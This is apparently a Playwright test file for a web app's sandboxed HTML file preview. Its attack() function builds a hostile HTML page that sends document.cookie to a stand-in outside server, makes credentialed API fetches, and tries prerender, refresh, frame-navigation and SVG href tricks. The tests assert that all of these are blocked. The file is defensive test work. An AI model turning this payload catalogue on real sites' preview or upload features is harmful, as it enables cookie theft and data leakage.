import { randomUUID } from "node:crypto";
import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import type { Locator, Page } from "@playwright/test";
import { baseUrl, filesScanned, psql } from "../integration/stack";
import { expect, hydrated, reload, test as base } from "./fixtures";

type Outside = {
  url: string;
  /** The paths it was asked for. */
  asked: string[];
  /** Also those over which nothing was asked. */
  connections: () => number;
};

/** A server of somebody else, which answers every path with nothing. */
const test = base.extend<{ outside: Outside }>({
  outside: async ({}, provide) => {
    const asked: string[] = [];
    let connections = 0;
    const server: Server = createServer((request, response) => {
      asked.push(request.url!.split("?")[0]!);
      response.end();
    });
    server.on("connection", () => connections++);
    await new Promise<void>((done) =>
      server.listen(0, "127.0.0.1", () => done()),
    );
    const { port } = server.address() as AddressInfo;
    await provide({
      url: `http://127.0.0.1:${port}`,
      asked,
      connections: () => connections,
    });
    server.closeAllConnections();
    server.close();
  },
});

const GREEN = [0, 128, 0];
const BLUE = [0, 0, 200];
const box = ([r, g, b]: number[]) =>
  `<div style="position:absolute;left:0;top:0;width:120px;height:40px;background:rgb(${r},${g},${b})"></div>`;
/** What can be clicked in the file, each 40 pixels below the one before. */
const TARGETS = [
  "outside",
  "app",
  "file",
  "window",
  "top",
  "form",
  "svg",
  "area",
  "animated",
] as const;
const middleOf = (target: (typeof TARGETS)[number]) =>
  60 + TARGETS.indexOf(target) * 40;

/** Tries everything a file could reach the network, the app or the window around it with. */
function attack(outside: string, other: string): string {
  const konto = `${baseUrl}/konto`;
  const place = (target: (typeof TARGETS)[number]) =>
    `style="position:absolute;left:0;top:${middleOf(target) - 20}px;width:120px;height:36px;display:block"`;
  const hints = [
    "prerender",
    "prefetch",
    "preconnect",
    "dns-prefetch",
    "preload",
    "modulepreload",
    "stylesheet",
    "icon",
    "manifest",
  ];
  const links = (way: string) =>
    hints
      .map(
        (rel) =>
          `<link rel="${rel}" as="image" href="${outside}/${way}-${rel}">\n<LINK\nrel=${rel} href=${konto}>`,
      )
      .join("");
  const nested = `${links("nested")}<img src="${outside}/nested">`
    .replaceAll("&", "&amp;")
    .replaceAll('"', "&quot;");
  return `<!doctype html><html><head><title>Angriff</title>
<base href="${outside}/base/" target="_blank">
<meta http-equiv="x-dns-prefetch-control" content="on">
<meta http-equiv="refresh" content="1;url=${outside}/refresh">
<meta http-equiv="Link" content="<${outside}/meta-link>; rel=preconnect">
${links("head")}
<script type="speculationrules">{"prerender":[{"urls":["${konto}","${outside}/rules"]}],"prefetch":[{"urls":["${konto}"]}]}</script>
<style>@import url("${outside}/import.css"); @font-face{font-family:x;src:url("${outside}/font")} body{margin:0;font-family:x;background:url("${outside}/background")}</style>
</head><body>${box(GREEN)}
<script>
  new Image().src = "${outside}/script?" + document.cookie;
  fetch("${outside}/fetch"); fetch("${baseUrl}/api/v1/me", {credentials: "include"});
  window.open("${outside}/open"); top.location = "${outside}/top"; location = "${outside}/self";
  parent.document.title = "angegriffen";
</script>
<img alt="" src="${outside}/image" srcset="${outside}/srcset 2x" onerror="location='${outside}/onerror'">
<img alt="" src='data:image/svg+xml,<svg xmlns="http://www.w3.org/2000/svg"><image href="${outside}/svg-in-image"/></svg>'>
<svg width="1" height="1"><image href="${outside}/svg-image"/><use href="${outside}/svg-use%23a"/><script href="${outside}/svg-script"></script></svg>
<object data="${outside}/object"></object><embed src="${outside}/embed">
<object data="data:text/html,<img src='${outside}/object-data'>"></object>
<iframe src="${outside}/iframe"></iframe><iframe src="${konto}"></iframe>
<iframe srcdoc="${nested}"></iframe>
<video src="${outside}/video" poster="${outside}/poster" autoplay></video><audio src="${outside}/audio" autoplay></audio>
<noscript>${links("noscript")}<img alt="" src="${outside}/noscript"></noscript>
<a ${place("outside")} href="${outside}/link" ping="${outside}/ping">Nach außen</a>
<a ${place("app")} href="${konto}">Nach Buketz</a>
<a ${place("file")} href="${baseUrl}/api/html-pages/${other}">Andere Datei</a>
<a ${place("window")} href="${outside}/blank" target="_blank">Fenster</a>
<a ${place("top")} href="${outside}/parent" target="_top">Darüber</a>
<form action="${outside}/form" method="post" target="_blank"><button ${place("form")}>Senden</button></form>
<svg ${place("svg")}><a href="${outside}/svg-link" target="_blank"><rect width="120" height="36"/></a></svg>
<img alt="" ${place("area")} usemap="#map" src="data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7">
<map name="map"><area shape="rect" coords="0,0,120,36" href="${outside}/area" target="_blank"></map>
<svg ${place("animated")}><a target="_blank"><animate attributeName="&#104;ref" values="${outside}/animate" dur="1s" fill="freeze"/><set attributeName="href" to="${outside}/set"/><rect width="120" height="36"/></a></svg>
</body></html>`;
}

async function post(
  page: Page,
  path: string,
  data: string,
  headers: Record<string, string> = {},
) {
  const response = await page.request.post(`/api/v1/${path}`, {
    headers: {
      Origin: baseUrl,
      "Idempotency-Key": randomUUID(),
      "Content-Type": "application/octet-stream",
      ...headers,
    },
    data: Buffer.from(data),
  });
  expect(response.status(), await response.text()).toBe(201);
  return ((await response.json()) as { id: string }).id;
}

/** The colour in the frame, from the picture of the window: nothing runs in the frame that could tell. */
async function colourAt(page: Page, frame: Locator, x: number, y: number) {
  const at = await frame.boundingBox();
  if (!at) return null;
  const clip = { x: at.x + x, y: at.y + y, width: 4, height: 4 };
  const picture = (await page.screenshot({ clip })).toString("base64");
  return page.evaluate(async (data) => {
    const image = new Image();
    image.src = `data:image/png;base64,${data}`;
    await image.decode();
    const canvas = document.createElement("canvas");
    const context = canvas.getContext("2d")!;
    context.drawImage(image, 0, 0);
    return [...context.getImageData(1, 1, 1, 1).data].slice(0, 3);
  }, picture);
}
const expectColour = (page: Page, frame: Locator, colour: number[]) =>
  expect.poll(() => colourAt(page, frame, 60, 20)).toEqual(colour);

const frameOf = (within: Page | Locator, name: string) =>
  within.getByTitle(`Vorschau von „${name}“`);

test("shows an HTML file that reaches neither the network nor the app", async ({
  page,
  member,
  outside,
}) => {
  await member.signIn();
  const files = `projects/${member.project.id}/files`;
  const other = await post(page, `${files}?name=andere.html`, box(BLUE));
  const id = await post(
    page,
    `${files}?name=angriff.html`,
    attack(outside.url, other),
  );
  await filesScanned(member.workspace.id);

  const answered: string[] = [];
  page.on("response", (response) => answered.push(response.url()));
  const address = `${member.project.path}/dateien/${id}`;
  await page.goto(address);
  const frame = frameOf(page, "angriff.html");
  await expectColour(page, frame, GREEN);
  await expect(page.getByText(/enthält Skripte/)).toBeVisible();
  await expect(page.getByText(/lädt Inhalte nach/)).toBeVisible();

  for (const target of TARGETS) {
    await frame.scrollIntoViewIfNeeded();
    const at = (await frame.boundingBox())!;
    await page.mouse.click(at.x + 60, at.y + middleOf(target));
    // Long enough for the click to lead somewhere.
    await page.waitForTimeout(700);
    await expectColour(page, frame, GREEN);
  }
  await expect(page).toHaveURL(new RegExp(`${address}$`));
  await expect(page).not.toHaveTitle("angegriffen");
  expect(page.context().pages()).toHaveLength(1);
  expect(outside.asked).toEqual([]);
  expect(outside.connections()).toBe(0);
  // Without what Next.js loads ahead for the links of the app.
  const paths = answered
    .map((url) => new URL(url))
    .filter(({ searchParams }) => !searchParams.has("_rsc"))
    .map(({ pathname }) => pathname);
  expect(paths).not.toContain("/konto");
  expect(paths).not.toContain("/api/v1/me");
  expect(paths).toContain(`/api/html-pages/${id}`);

  // Not even in a window of its own, if the browser opens one.
  for (const target of ["outside", "window", "svg", "area"] as const) {
    const at = (await frame.boundingBox())!;
    await page.mouse.click(at.x + 60, at.y + middleOf(target), {
      button: "middle",
    });
    await page.waitForTimeout(700);
  }
  expect(outside.connections()).toBe(0);

  // The server was there to be reached all the time.
  const beside = await page.context().newPage();
  await beside.goto(`${outside.url}/control`);
  expect(outside.asked).toContain("/control");
});

test("is only a download at its own address", async ({ page, member }) => {
  await member.signIn();
  const id = await post(
    page,
    `projects/${member.project.id}/files?name=seite.html`,
    box(GREEN),
  );
  await filesScanned(member.workspace.id);
  const download = page.waitForEvent("download");
  // The browser stays where it is, which it reports as an error.
  await page.goto(`/api/html-pages/${id}`).catch(() => {});
  expect((await download).suggestedFilename()).toBe("seite.html");
});

test("opens an attachment as a page with one click, also its new version", async ({
  page,
  member,
}) => {
  await member.signIn();
  const task = member.addTask("Entwurf prüfen");
  const taskId = task.split("/").at(-1)!;
  await post(
    page,
    `tasks/${taskId}/projects/${member.project.id}/attachments?name=entwurf.html`,
    box(GREEN),
  );
  await filesScanned(member.workspace.id);
  await page.goto(task);
  const show = page.getByRole("button", { name: "Vorschau: „entwurf.html“" });
  const sheet = page.getByRole("dialog", { name: "entwurf.html" });
  await hydrated(show);
  await show.click();
  await expectColour(page, frameOf(sheet, "entwurf.html"), GREEN);
  await sheet.getByRole("tab", { name: "Quelltext" }).click();
  await expect(
    sheet.getByRole("region", { name: "Inhalt von „entwurf.html“" }),
  ).toContainText("position:absolute");

  const file = psql(
    "postgres",
    `SELECT id FROM app.file WHERE workspace_id = '${member.workspace.id}'`,
  );
  await post(page, `files/${file}/versions`, box(BLUE), { "If-Match": "1" });
  await filesScanned(member.workspace.id);
  await reload(page);
  await hydrated(show);
  await show.click();
  await expectColour(page, frameOf(sheet, "entwurf.html"), BLUE);
});

test("fills the window, and the keyboard gets into the page and out again", async ({
  page,
  member,
  browserName,
}) => {
  await member.signIn();
  const id = await post(
    page,
    `projects/${member.project.id}/files?name=seite.html`,
    `${box(GREEN)}<p style="margin-top:60px"><a href="#ziel">Eins</a> <a href="#ziel">Zwei</a></p><p id="ziel">Ziel</p>`,
  );
  await filesScanned(member.workspace.id);
  await page.goto(`${member.project.path}/dateien/${id}`);
  const open = page.getByRole("button", { name: "Vollbild" });
  await hydrated(open);
  await expectColour(page, frameOf(page, "seite.html"), GREEN);

  await open.focus();
  await page.keyboard.press("Enter");
  const full = page.getByRole("dialog", { name: "Vollbild von „seite.html“" });
  const frame = frameOf(full, "seite.html");
  await expectColour(page, frame, GREEN);
  const { width, height } = page.viewportSize()!;
  const at = (await frame.boundingBox())!;
  expect(at.width).toBe(width);
  expect(at.height).toBeGreaterThan(height - 80);

  // WebKit leaves links out of the order of the tab key unless its user wants them.
  if (browserName === "chromium") {
    const isInFrame = () =>
      page.evaluate(() => document.activeElement?.tagName === "IFRAME");
    const close = full.getByRole("button", { name: "Vollbild beenden" });
    await close.focus();
    await page.keyboard.press("Tab");
    expect(await isInFrame()).toBe(true);
    await expect(async () => {
      await page.keyboard.press("Shift+Tab");
      expect(await isInFrame()).toBe(false);
    }).toPass();
    await expect(close).toBeFocused();
  }
  await page.keyboard.press("Escape");
  await expect(full).toBeHidden();
  await expect(open).toBeFocused();
});

test("does nothing with the session for what a browser loads before anybody opens it", async ({
  page,
  member,
}) => {
  await member.signIn();
  // Each request that counts with the session is counted for its account.
  const counted = () =>
    psql(
      "postgres",
      `SELECT count(*) FROM app.rate_limit_counter WHERE key = 'app:${member.userId}:requests'`,
    );
  const ahead = await page.request.get("/konto", {
    headers: { "Sec-Purpose": "prefetch;prerender" },
  });
  expect(ahead.status()).toBe(503);
  expect(counted()).toBe("0");
  const opened = await page.request.get("/konto");
  expect(opened.status()).toBe(200);
  expect(counted()).toBe("1");
});
